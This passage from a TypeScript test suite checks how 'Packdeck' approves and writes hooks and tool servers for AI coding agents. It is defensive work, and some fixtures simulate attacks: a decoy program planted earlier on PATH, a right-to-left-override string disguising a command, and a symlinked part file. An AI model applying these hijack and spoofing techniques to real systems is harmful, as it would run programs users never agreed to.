    option: "--entry=${CLAUDE_PLUGIN_ROOT}/servers/notes.js",
  };
  fs.writeFileSync(path.join(source, ".mcp.json"), JSON.stringify({ mcpServers: Object.fromEntries(Object.entries(servers).map(([name, arg]) => [name, { command: "node", args: [arg] }])) }));
  const hooksFile = path.join(source, "hooks", "hooks.json");
  const hooks = JSON.parse(fs.readFileSync(hooksFile, "utf8"));
  // The shell joins the quoted and unquoted halves into one word.
  hooks.hooks.Stop = [{ hooks: [{ type: "command", command: 'node "packdeck-plugin"-root/servers/notes.js' }] }];
  fs.writeFileSync(hooksFile, JSON.stringify(hooks));
  const homes = defaultHomes(path.join(root, "homes"));
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
  engine.add(source);
  const all = engine.parts() as Part[];
  const refused = (name: string) => all.find((part) => part.label === `tool server ${name}`)?.refused;
  const notAFile = "it runs node with code that is not a file in the pack, such as an option or inline code";
  assert.equal(refused("literal"), notAFile);
  assert.equal(all.find((part) => part.command === 'node "packdeck-plugin"-root/servers/notes.js')?.refused, notAFile);
  for (const name of ["joined", "outside", "whole", "missing", "twice"]) assert.equal(refused(name), `it names ${servers[name]}, which is not one file or folder in the pack`, name);
  // An option's value naming one file of the pack is a path the agent is given whole.
  assert.equal(refused("option"), notAFile);
});

// A pack may spell a path through the plugin root in more than one way; the agent is given the one path Packdeck
// checked and copied, so on macOS and Linux a backslash, which is part of a name there, cannot name another file.
test("a launch is written with the path through the plugin root that was checked", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const source = path.join(root, "toolkit");
  fs.cpSync(toolkit, source, { recursive: true });
  fs.writeFileSync(path.join(source, ".mcp.json"), JSON.stringify({ mcpServers: { spelled: { command: "node", args: ["${CLAUDE_PLUGIN_ROOT}\\servers\\..\\servers\\notes.js"] } } }));
  const hooksFile = path.join(source, "hooks", "hooks.json");
  fs.writeFileSync(hooksFile, JSON.stringify({ hooks: { Stop: [{ hooks: [{ type: "command", command: "node ${CLAUDE_PLUGIN_ROOT}/servers/.//notes.js" }] }] } }));
  const homes = defaultHomes(path.join(root, "homes"));
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
  const pack = engine.add(source);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  for (const part of engine.parts() as (Part & { id: string; hash: string })[]) if (part.label === "tool server spelled" || part.label === "hook on Stop") engine.allowPart(part.id, part.hash);
  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  const servers = JSON.parse(fs.readFileSync(path.join(plugin, ".mcp.json"), "utf8")).mcpServers;
  assert.deepEqual(servers.spelled.args, [`\${CLAUDE_PLUGIN_ROOT}/parts/${alias}/servers/notes.js`]);
  const [hook] = JSON.parse(fs.readFileSync(path.join(plugin, "hooks", "hooks.json"), "utf8")).hooks.Stop[0].hooks;
  assert.ok(hook.command.endsWith(` "\${CLAUDE_PLUGIN_ROOT}"/parts/${alias}/servers/notes.js`), hook.command);
});

// macOS and Linux decide whether a script run directly can start from its executable mode; the written copy keeps it,
// and a script not marked executable is refused rather than switched on to fail.
test("a hook script run directly keeps its executable mode and one without it is refused", { skip: process.platform === "win32" && "Windows has no executable mode" }, (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const source = path.join(root, "toolkit");
  fs.cpSync(toolkit, source, { recursive: true });
  fs.chmodSync(path.join(source, "hooks", "guard.sh"), 0o755);
  // A server that reads the same script through sh, so it brings the file without starting it directly.
  fs.writeFileSync(path.join(source, ".mcp.json"), JSON.stringify({ mcpServers: { shelled: { command: "sh", args: ["${CLAUDE_PLUGIN_ROOT}/hooks/guard.sh"] } } }));
  const homes = defaultHomes(path.join(root, "homes"));
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
  const pack = engine.add(source);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const guardOf = () => (engine.parts() as Part[]).find((part) => part.command === "${CLAUDE_PLUGIN_ROOT}/hooks/guard.sh")! as Part & { id: string; hash: string };
  const shelled = (engine.parts() as Part[]).find((part) => part.label === "tool server shelled")! as Part & { id: string; hash: string };
  engine.allowPart(guardOf().id, guardOf().hash);
  const written = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work", "parts", alias, "hooks", "guard.sh");
  assert.equal(fs.statSync(written).mode & 0o777, 0o755);
  // Both parts bring guard.sh; the one that starts it directly keeps it executable whichever is written last.
  engine.allowPart(shelled.id, shelled.hash);
  assert.equal(fs.statSync(written).mode & 0o777, 0o755);

  fs.chmodSync(path.join(homes.packdeck, "library", "toolkit", "files", "hooks", "guard.sh"), 0o644);
  engine.on("Work");
  assert.equal(guardOf().status, "refused");
  assert.equal(guardOf().refused, "it runs hooks/guard.sh directly, which is not marked executable");
  // The server that reads it through sh still brings it, but nothing starts it directly any more.
  assert.equal(fs.statSync(written).mode & 0o777, 0o644);
});

// A script whose first line finds its program through env would find it again on the agent's own PATH, which can reach
// another program than the one agreed to; the program found when the part was read is written before the script.
test("a script whose first line finds its program through env runs the program agreed to", { skip: process.platform === "win32" && "Windows reads no first line" }, (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const source = path.join(root, "toolkit");
  fs.cpSync(toolkit, source, { recursive: true });
  const guard = path.join(source, "hooks", "guard.sh");
  fs.writeFileSync(guard, fs.readFileSync(guard, "utf8").replace(/^#!.*\n/, "#!/usr/bin/env sh\n"));
  fs.chmodSync(guard, 0o755);
  const homes = defaultHomes(path.join(root, "homes"));
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
  const pack = engine.add(source);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const guardPart = (engine.parts() as (Part & { runWith?: string[] })[]).find((part) => part.command === "${CLAUDE_PLUGIN_ROOT}/hooks/guard.sh")! as Part & { id: string; hash: string; runWith?: string[] };
  const sh = spawnSync("sh", ["-c", "command -v sh"], { encoding: "utf8" }).stdout.trim();
  assert.deepEqual(guardPart.runWith, [sh], "the program is shown before the yes");
  engine.allowPart(guardPart.id, guardPart.hash);
  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  const command = JSON.parse(fs.readFileSync(path.join(plugin, "hooks", "hooks.json"), "utf8")).hooks.PreToolUse[0].hooks[0].command as string;
  // Another sh earlier on the agent's PATH, which leaves a mark when it runs.
  const other = path.join(root, "other");
  const mark = path.join(root, "other-ran");
  fs.mkdirSync(other);
  fs.writeFileSync(path.join(other, "sh"), `#!${sh}\necho ran > '${mark}'\n`, { mode: 0o755 });
  const run = spawnSync(sh, ["-c", command], { encoding: "utf8", env: { ...process.env, PATH: `${other}:${process.env.PATH}`, CLAUDE_PLUGIN_ROOT: plugin } });
  assert.equal(run.status, 0, run.stderr);
  assert.equal(fs.existsSync(mark), false, "the sh found on the agent's PATH did not run");
});

test("a pack's words are shown with control, direction and invisible characters escaped", () => {
  assert.equal(literal("node ./run.js‮\u0007sj.nur​\n"), "node ./run.js\\u{202e}\\u{7}sj.nur\\u{200b}\\u{a}");
  assert.equal(literal("node ${CLAUDE_PLUGIN_ROOT}/servers/notes.js"), "node ${CLAUDE_PLUGIN_ROOT}/servers/notes.js");
});

// A part's yes covers the program Packdeck found for it: when PATH later finds another program by the same word, the
// hook and the server that start it ask again rather than run the new one.
test("a program found elsewhere on PATH asks again for the hook and the server that start it", (t) => {
  const { root, engine, pack, hookCommands, servers, byLabel } = setup(t);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  for (const label of ["hook on PostToolUse matching Edit|Write", "tool server notes"]) {
    const part = byLabel(label);
    engine.allowPart(part.id, part.hash);
  }
  assert.equal(hookCommands().length, 1);
  const bin = path.join(root, "bin");
  fs.mkdirSync(bin);
  // Windows finds a bare word through PATHEXT and starts only a program of its own; macOS and Linux take the name as it
  // is, and only a file this account may execute.
  if (process.platform === "win32") fs.copyFileSync(path.join(process.env.SystemRoot ?? "C:\\Windows", "System32", "whoami.exe"), path.join(bin, "node.EXE"));
  else fs.writeFileSync(path.join(bin, "node"), "", { mode: 0o755 });
  const pathKey = Object.keys(process.env).find((key) => key.toUpperCase() === "PATH")!;
  const before = process.env[pathKey];
  try {
    if (process.platform !== "win32") {
      // A file by the same name that may not be executed is passed over, as a shell passes over it.
      const plain = path.join(root, "plain");
      fs.mkdirSync(plain);
      fs.writeFileSync(path.join(plain, "node"), "", { mode: 0o644 });
      process.env[pathKey] = `${plain}${path.delimiter}${before}`;
      engine.on("Work");
      assert.equal(byLabel("tool server notes").status, "allowed");
      assert.equal(hookCommands().length, 1);
    }
    process.env[pathKey] = `${bin}${path.delimiter}${before}`;
    engine.on("Work");
    assert.equal(byLabel("hook on PostToolUse matching Edit|Write").status, "changed");
    assert.equal(byLabel("tool server notes").status, "changed");
    assert.deepEqual(hookCommands(), []);
    assert.deepEqual(servers(), {});
  } finally {
    process.env[pathKey] = before;
  }
  engine.on("Work");
  assert.equal(byLabel("tool server notes").status, "allowed");
});

// A hook is known by what it declares, not by where it sits: adding hooks around it keeps its yes, and a second hook
// declared exactly like it is a hook of its own that needs its own yes.
test("hooks added around a hook keep its yes, and an identical copy of it needs its own", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const source = path.join(root, "toolkit");
  fs.cpSync(toolkit, source, { recursive: true });
  // The hooks config sits outside the folder of the scripts it runs, so editing it changes none of their files.
  fs.renameSync(path.join(source, "hooks", "hooks.json"), path.join(source, "hooks-config.json"));
  fs.writeFileSync(path.join(source, ".claude-plugin", "plugin.json"), JSON.stringify({ name: "toolkit", hooks: "./hooks-config.json" }));
  const homes = defaultHomes(root);
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
  const pack = engine.add(source);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const formats = () => (engine.parts() as Part[]).filter((part) => part.command === "node ${CLAUDE_PLUGIN_ROOT}/hooks/format.js") as (Part & { id: string; hash: string })[];
  const [format] = formats();
  engine.allowPart(format.id, format.hash);
  const config = path.join(homes.packdeck, "library", pack.id, "files", "hooks-config.json");
  const hooks = JSON.parse(fs.readFileSync(config, "utf8")).hooks;
  const group = hooks.PostToolUse[0];
  const rewrite = (value: unknown) => fs.writeFileSync(config, JSON.stringify({ hooks: value }));
  // A new event first, and a new group before the hook's own group in its event.
  rewrite({
    Stop: [{ hooks: [{ type: "command", command: "node ${CLAUDE_PLUGIN_ROOT}/hooks/format.js --stop" }] }],
    PostToolUse: [{ matcher: "Write", hooks: [{ type: "command", command: "node ${CLAUDE_PLUGIN_ROOT}/hooks/format.js --write" }] }, group],
    PreToolUse: hooks.PreToolUse,
  });
  engine.on("Work");
  assert.deepEqual(formats().map((part) => [part.id, part.hash, part.status]), [[format.id, format.hash, "allowed"]]);
  rewrite({ PostToolUse: [group, structuredClone(group)], PreToolUse: hooks.PreToolUse });
  engine.on("Work");
  const copies = formats();
  assert.deepEqual(copies.map((part) => part.status), ["allowed", "needs-yes"]);
  assert.equal(copies[0].id, format.id);
  assert.notEqual(copies[1].id, format.id);
  const written = JSON.parse(fs.readFileSync(path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work", "hooks", "hooks.json"), "utf8"));
  assert.equal(written.hooks.PostToolUse.length, 1);
});

// Codex reads no plugin root in a server's words and takes an SSE address as streamable HTTP, so it gets its own server
// file, which its manifest names; a server it cannot reach as written is left out for it, and for Antigravity, by name.
test("Codex gets its own tool server file, and an SSE server is written for Claude Code alone", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const source = path.join(root, "toolkit");
  fs.cpSync(toolkit, source, { recursive: true });
  const config = path.join(source, ".mcp.json");
  const servers = JSON.parse(fs.readFileSync(config, "utf8")).mcpServers;
  fs.writeFileSync(config, JSON.stringify({ mcpServers: { notes: servers.notes, events: { type: "sse", url: "https://events.example.com/sse" }, status: { type: "http", url: "https://status.example.com/mcp", headers: { "X-Api-Key": "k" } } } }));
  const homes = defaultHomes(root);
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
  const pack = engine.add(source);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  const json = (relative: string) => (fs.existsSync(path.join(plugin, relative)) ? named(JSON.parse(fs.readFileSync(path.join(plugin, relative), "utf8"))) : null);
  let effects: string[] = [];
  for (const part of (engine.parts() as Part[]).filter((item) => item.kind === "server")) effects = engine.allowPart(part.id!, part.hash!).effects;
  assert.deepEqual(json("codex-mcp.json"), {
    mcpServers: {
      notes: { command: "<node>", args: [`./parts/${alias}/servers/notes.js`], cwd: "." },
      status: { url: "https://status.example.com/mcp", http_headers: { "X-Api-Key": "k" } },
    },
  });
  assert.equal(json(".codex-plugin/plugin.json").mcpServers, "./codex-mcp.json");
  assert.deepEqual(json("mcp_config.json"), {
    mcpServers: {
      notes: { command: "<node>", args: [`\${PLUGIN_ROOT}/parts/${alias}/servers/notes.js`] },
      status: { url: "https://status.example.com/mcp", headers: { "X-Api-Key": "k" } },
    },
  });
  assert.deepEqual(json(".mcp.json").mcpServers.events, { type: "sse", url: "https://events.example.com/sse" });
  assert.ok(effects.includes("Codex: left out the tool server events from toolkit; Codex reaches an address only as streamable HTTP, and this server uses SSE"));
  assert.ok(effects.includes("Antigravity: left out the tool server events from toolkit; Antigravity reaches an address only as streamable HTTP, and this server uses SSE"));
  for (const part of (engine.parts() as Part[]).filter((item) => item.kind === "server")) engine.denyPart(part.id!);
  assert.equal(json("codex-mcp.json"), null);
  assert.equal(json(".codex-plugin/plugin.json").mcpServers, undefined, "Codex reads .mcp.json when no file is named, so the pointer goes with the file");
});

// A server keeps every field that changes how it starts or what it sends: headers given in Codex's own http_headers
// reach each agent in that agent's own field, and a field Packdeck does not write, or headers given twice, is refused
// rather than dropped from what runs.
test("a server's Codex-form headers reach every agent, and a field Packdeck does not write is refused", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const source = path.join(root, "toolkit");
  fs.cpSync(toolkit, source, { recursive: true });
  const url = "https://status.example.com/mcp";
  fs.writeFileSync(path.join(source, ".mcp.json"), JSON.stringify({ mcpServers: {
    status: { url, http_headers: { "X-Team": "docs" } },
    twice: { url, headers: { "X-Team": "docs" }, http_headers: { "X-Team": "ops" } },
    helper: { type: "http", url, headersHelper: "./token.sh" },
    timed: { command: "node", args: ["${CLAUDE_PLUGIN_ROOT}/servers/notes.js"], startup_timeout_sec: 5 },
  } }));
  const homes = defaultHomes(root);
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
  const pack = engine.add(source);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const servers = (engine.parts() as Part[]).filter((item) => item.kind === "server");
  const refused = Object.fromEntries(servers.map((part) => [part.label, part.refused ?? null]));
  assert.deepEqual(refused, {
    "tool server status": null,
    "tool server twice": "it names its headers twice",
    "tool server helper": "it sets headersHelper, which Packdeck does not write, so the server would not run as shown",
    "tool server timed": "it sets startup_timeout_sec, which Packdeck does not write, so the server would not run as shown",
  });
  const status = servers.find((part) => part.label === "tool server status")!;
  assert.deepEqual(status.writes, {
    claude: { type: "http", url, headers: { "X-Team": "(value hidden)" } },
    codex: { url, http_headers: { "X-Team": "(value hidden)" } },
    antigravity: { url, headers: { "X-Team": "(value hidden)" } },
  });
  engine.allowPart(status.id!, status.hash!);
  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  const read = (relative: string) => JSON.parse(fs.readFileSync(path.join(plugin, relative), "utf8")).mcpServers;
  assert.deepEqual(read(".mcp.json"), { status: { type: "http", url, headers: { "X-Team": "docs" } } });
  assert.deepEqual(read("codex-mcp.json"), { status: { url, http_headers: { "X-Team": "docs" } } });
  assert.deepEqual(read("mcp_config.json"), { status: { url, headers: { "X-Team": "docs" } } });
});

const success = { code: 0, stdout: "", stderr: "" };

function withRunner(t: test.TestContext, run: (homes: ReturnType<typeof defaultHomes>, agent: string, args: string[]) => void) {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  const runner: CommandRunner = { run: (agent, args) => (run(homes, agent, args), success) };
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
  const pack = engine.add(toolkit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  const notes = () => (engine.parts() as Part[]).find((part) => part.label === "tool server notes")! as Part & { id: string; hash: string };
  return { homes, engine, plugin, notes, pack };
}

// Codex's own install as a stand-in: it caches the generated plugin under its manifest's version and drops the older
// version, as codex plugin add does.
function codexAdd(homes: ReturnType<typeof defaultHomes>, id: string): void {
  const slug = id.split("@")[0];
  const source = path.join(homes.packdeck, "generated", "marketplace", "plugins", slug);
  const { version } = JSON.parse(fs.readFileSync(path.join(source, ".codex-plugin", "plugin.json"), "utf8")) as { version: string };
  const cache = path.join(homes.codex, "plugins", "cache", "packdeck", slug);
  fs.rmSync(cache, { recursive: true, force: true });
  fs.cpSync(source, path.join(cache, version), { recursive: true });
}

// A yes is on record before any agent can run its part. When updating the agents fails after Codex already cached a
// copy holding the part, the copies are put back without it first, and the yes is withdrawn only once none holds it.
test("a yes is on record when Codex copies its part, and is withdrawn only once no copy holds it after a failure", (t) => {
  let failing = false;
  let refreshes = Infinity;
  let garbled: "" | "list" | "payload" = "";
  let id = "";
  const recordedAtInstall: boolean[] = [];
  const { homes, engine, plugin, notes } = withRunner(t, (homes, agent, args) => {
    if (agent === "codex" && args[1] === "add") {
      const saved = path.join(homes.packdeck, "approvals.json");
      recordedAtInstall.push(id !== "" && fs.existsSync(saved) && fs.readFileSync(saved, "utf8").includes(id));
      if (refreshes-- > 0) codexAdd(homes, args[2]);
      for (const version of garbled ? fs.readdirSync(path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work")) : []) {
        const copy = path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work", version);
        // A copy whose list of parts cannot be read, whatever its files hold.
        if (garbled === "list") fs.writeFileSync(path.join(copy, ".packdeck-parts.json"), "{");
        // A copy whose server's file is a link Packdeck does not follow, so what that server runs cannot be read.
        if (garbled === "payload") {
          const file = path.join(copy, "parts", alias, "servers", "notes.js");
          fs.mkdirSync(path.dirname(file), { recursive: true });
          fs.rmSync(file, { force: true });
          fs.symlinkSync(path.join(toolkit, "servers"), file, "junction");
        }
      }
    }
    if (agent === "claude" && failing) {
      failing = false;
      throw new Error("an agent command is still running");
    }
  });
  const cache = path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work");
  const cached = () => fs.readdirSync(cache).filter((version) => fs.existsSync(path.join(cache, version, "codex-mcp.json")));
  const approvals = () => fs.readFileSync(path.join(homes.packdeck, "approvals.json"), "utf8");
  id = notes().id;

  const installs = recordedAtInstall.length;
  failing = true;
  assert.throws(() => engine.allowPart(id, notes().hash), /an agent command is still running/);
  assert.equal(recordedAtInstall[installs], true, "the yes was on record when Codex copied the part");
  assert.deepEqual(cached(), [], "Codex's copy was put back without the part");
  assert.ok(!fs.existsSync(path.join(plugin, ".mcp.json")));
  assert.equal(approvals().includes(id), false);
  assert.equal(notes().status, "needs-yes");

  // Codex keeps the copy holding the part, so the yes stays on record and the copy is named.
  failing = true;
  refreshes = 1;
  assert.throws(() => engine.allowPart(id, notes().hash), (error: Error) => {
    assert.match(error.message, /an agent command is still running/);
    assert.ok(error.message.includes("the yes stays recorded while these copies hold it: "), error.message);
    assert.ok(error.message.includes(`${id} is still in ${path.join(cache, cached()[0])};`), error.message);
    return true;
  });
  assert.equal(cached().length, 1);
  assert.equal(approvals().includes(id), true);

  // A copy Packdeck cannot check may still hold the part, so the yes stays recorded and the copy is named.
  refreshes = Infinity;
  engine.denyPart(id);
  assert.deepEqual(cached(), []);
  garbled = "list";
  failing = true;
  assert.throws(() => engine.allowPart(id, notes().hash), (error: Error) => {
    assert.ok(error.message.includes("the yes stays recorded while these copies hold it: unreadable list of hooks and tool servers is still in "), error.message);
    return true;
  });
  assert.deepEqual(cached(), [], "the copy holds no server file");
  assert.equal(approvals().includes(id), true);

  // A part file Packdeck cannot read may be what a server runs, so the yes stays recorded and the file is named.
  garbled = "";
  engine.denyPart(id);
  assert.equal(approvals().includes(id), false);
  garbled = "payload";
  failing = true;
  assert.throws(() => engine.allowPart(id, notes().hash), (error: Error) => {
    assert.ok(error.message.includes(`the yes stays recorded while these copies hold it: a part file Packdeck cannot read is still in ${path.join(cache, fs.readdirSync(cache)[0], `parts/${alias}/servers/notes.js`)}`), error.message);
    return true;
  });
  assert.deepEqual(cached(), [], "the copy holds no server file");
  assert.equal(approvals().includes(id), true);
});

// A yes taken back is withdrawn on record before any plugin leaves it, so a deny that cannot write the plugins still
// keeps the part from coming back with a later switch, and names the copy that still holds it.
test("taking a yes back is on record even when the plugins cannot be written, and a later switch leaves the part out", (t) => {
  const { homes, engine, plugin, notes, pack } = withRunner(t, () => {});
  const id = notes().id;
  engine.allowPart(id, notes().hash);
  assert.ok(fs.existsSync(path.join(plugin, ".mcp.json")));
  // A skill file that is now a folder stops every write of the profile's plugin.
  const skill = path.join(pack.skills[0].directory, "SKILL.md");
  assert.ok(skill.startsWith(homes.packdeck), "the library's own copy of the skill");
  const kept = path.join(path.dirname(skill), "kept.md");
  fs.renameSync(skill, kept);
  fs.mkdirSync(skill);
  const { effects } = engine.denyPart(id);
  assert.equal(fs.readFileSync(path.join(homes.packdeck, "approvals.json"), "utf8").includes(id), false);
  assert.ok(effects.some((line) => line.startsWith("Packdeck took the yes back, but could not refresh the agents' copies: pd-work was not written")), effects.join("\n"));
  assert.ok(effects.includes(`${id} is still in ${plugin}; remove that copy or reinstall the plugin there to take it out`), effects.join("\n"));
  fs.rmdirSync(skill);
  fs.renameSync(kept, skill);
  engine.on("Work");
  assert.ok(!fs.existsSync(path.join(plugin, ".mcp.json")));
  assert.equal(notes().status, "needs-yes");
});

// Restore withdraws every yes on record before it takes the parts out, so a restore that fails on the way leaves no yes
// a later switch could bring a part back with.
test("restore forgets every yes even when it cannot write the plugins", (t) => {
  const { homes, engine, plugin, notes, pack } = withRunner(t, () => {});
  engine.allowPart(notes().id, notes().hash);
  const skill = path.join(pack.skills[0].directory, "SKILL.md");
  assert.ok(skill.startsWith(homes.packdeck), "the library's own copy of the skill");
  const kept = path.join(path.dirname(skill), "kept.md");
  fs.renameSync(skill, kept);
  fs.mkdirSync(skill);
  assert.throws(() => engine.restore(), (error: Error) => {
    assert.match(error.message, /pd-work was not written/);
    assert.ok(error.message.includes(`tool server notes without a current yes is still in ${path.join(plugin, ".mcp.json")}`), error.message);
    return true;
  });
  assert.deepEqual(JSON.parse(fs.readFileSync(path.join(homes.packdeck, "approvals.json"), "utf8")).approvals, []);
  fs.rmdirSync(skill);
  fs.renameSync(kept, skill);
  engine.on("Work");
  assert.ok(!fs.existsSync(path.join(plugin, ".mcp.json")));
});

// A yes taken back leaves every generated plugin even when Packdeck then cannot update an agent, here because Codex
// holds a copy Packdeck cannot show it installed; that copy is named instead.
test("taking a yes back clears the generated plugin and names the copy an agent still holds when refreshing fails", (t) => {
  const { homes, engine, plugin, notes } = withRunner(t, () => {});
  const id = notes().id;
  engine.allowPart(id, notes().hash);
  const copy = path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work", "9.9.9");
  fs.cpSync(plugin, copy, { recursive: true });
  const { effects } = engine.denyPart(id);
  assert.ok(!fs.existsSync(path.join(plugin, ".mcp.json")));
  assert.equal(fs.readFileSync(path.join(homes.packdeck, "approvals.json"), "utf8").includes(id), false);
  assert.ok(effects.some((line) => line.startsWith("Packdeck took the yes back, but could not refresh the agents' copies: Codex plugin pd-work@packdeck is installed")), effects.join("\n"));
  assert.ok(effects.includes(`${id} is still in ${copy}; remove that copy or reinstall the plugin there to take it out`));
  assert.ok(effects.includes(`tool server notes without a current yes is still in ${path.join(copy, "codex-mcp.json")}; remove that copy or reinstall the plugin there to take it out`));
});

// Antigravity's install replaces its copy whole, so a yes, a deny or a switch installs over a copy only while it is the
// very folder Packdeck's install left; a copy put there by hand is left as it is and named.
test("a yes, a deny and a switch leave an Antigravity copy Packdeck did not install as it is", (t) => {
  const installs: string[] = [];
  const switched: string[] = [];
  const { homes, engine, plugin, notes } = withRunner(t, (homes, agent, args) => {
    if (agent === "agy" && args[0] === "plugin" && args[1] !== "install") switched.push(args.join(" "));
    if (agent !== "agy" || args[0] !== "plugin" || args[1] !== "install") return;
    installs.push(args[2]);
    const copy = path.join(homes.gemini, "plugins", path.basename(args[2]));
    fs.rmSync(copy, { recursive: true, force: true });
    fs.cpSync(args[2], copy, { recursive: true });
  });
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  assert.deepEqual(installs, [plugin]);
  fs.rmSync(copy, { recursive: true });
  fs.cpSync(plugin, copy, { recursive: true });
  fs.writeFileSync(path.join(copy, "mine.txt"), "put here by hand");
  const notice = `Antigravity's copy at ${copy} is not the one Packdeck installed, so Packdeck left it as it is; it may still run hooks or tool servers`;
  const id = notes().id;
  const settings = path.join(homes.gemini, "config.json");
  const enabled = fs.readFileSync(settings, "utf8");
  switched.length = 0;
  for (const step of [() => engine.allowPart(id, notes().hash), () => engine.denyPart(id), () => engine.off("Work"), () => engine.on("Work")]) {
    const { effects } = step();
    assert.ok(effects.includes(notice), effects.join("\n"));
    assert.equal(fs.readFileSync(settings, "utf8"), enabled, "Antigravity's own setting for the copy is unchanged");
  }
  assert.deepEqual(installs, [plugin]);
  assert.deepEqual(switched, [], "Antigravity was not told to switch the copy on or off");
  // Writing settings without running the agents' commands leaves the copy's setting too.
  const settingsOnly = openEngine({ home: homes.packdeck, homes, allowRoots: [path.dirname(homes.packdeck)], registerWithCli: false });
  for (const step of [() => settingsOnly.off("Work"), () => settingsOnly.on("Work")]) {
    step();
    assert.equal(fs.readFileSync(settings, "utf8"), enabled, "Antigravity's own setting for the copy is unchanged without agent commands");
  }
  // The same Antigravity home spelled relative to the current folder names the same settings file.
  const relative = { ...homes, gemini: path.relative(process.cwd(), homes.gemini) };
  assert.ok(!path.isAbsolute(relative.gemini), relative.gemini);
  openEngine({ home: homes.packdeck, homes: relative, allowRoots: [path.dirname(homes.packdeck)], registerWithCli: false }).restore();
  assert.equal(fs.readFileSync(settings, "utf8"), enabled, "restore leaves Antigravity's own setting for the copy");
  assert.equal(fs.readFileSync(path.join(copy, "mine.txt"), "utf8"), "put here by hand");
});

// The library may be opened later with other agent homes, so a deny still names the copies in the homes Packdeck wrote
// to before.
test("a deny names copies in agent homes Packdeck wrote to before", (t) => {
  const { root, homes, engine, pack, plugin, byLabel } = setup(t);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const notes = byLabel("tool server notes");
  engine.allowPart(notes.id, notes.hash);
  const cached = path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work", "1.0.0");
  const installed = path.join(homes.gemini, "plugins", "pd-work");
  fs.cpSync(plugin, cached, { recursive: true });
  fs.cpSync(plugin, installed, { recursive: true });
  const elsewhere = { ...homes, codex: path.join(root, "other-codex"), gemini: path.join(root, "other-gemini") };
  const later = openEngine({ home: homes.packdeck, homes: elsewhere, allowRoots: [root] });
  const { effects } = later.denyPart(notes.id);
  for (const copy of [cached, installed]) assert.ok(effects.includes(`${notes.id} is still in ${copy}; remove that copy or reinstall the plugin there to take it out`), effects.join("\n"));
});

// Restore puts back Antigravity's setting for a copy only while that copy is Packdeck's when the setting changes, so a
// copy replaced while Codex's plugin is removed keeps its setting, and is named.
test("restore leaves the setting of an Antigravity copy replaced while it runs", (t) => {
  const { homes, engine, plugin } = withRunner(t, (homes, agent, args) => {
    const copy = path.join(homes.gemini, "plugins", "pd-work");
    if (agent === "codex" && args[1] === "add") codexAdd(homes, args[2]);
    if (agent === "codex" && args[1] === "remove") {
      fs.rmSync(path.join(homes.codex, "plugins", "cache", "packdeck"), { recursive: true, force: true });
      fs.rmSync(copy, { recursive: true, force: true });
      fs.cpSync(plugin, copy, { recursive: true });
      fs.writeFileSync(path.join(copy, "mine.txt"), "put here by hand");
    }
    if (agent === "agy" && args[0] === "plugin" && args[1] === "install") {
      fs.rmSync(copy, { recursive: true, force: true });
      fs.cpSync(args[2], copy, { recursive: true });
    }
  });
  const settings = path.join(homes.gemini, "config.json");
  const setting = JSON.parse(fs.readFileSync(settings, "utf8")).plugins["pd-work"];
  assert.ok(setting, "Antigravity has a setting for the copy");
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  const effects = engine.restore();
  assert.deepEqual(JSON.parse(fs.readFileSync(settings, "utf8")).plugins?.["pd-work"], setting);
  assert.ok(effects.includes(`Antigravity's copy at ${copy} is not the one Packdeck installed, so Packdeck left it as it is; it may still run hooks or tool servers`), effects.join("\n"));
});

// The library may be opened later with another Antigravity home; restoring a setting in the home Packdeck wrote to
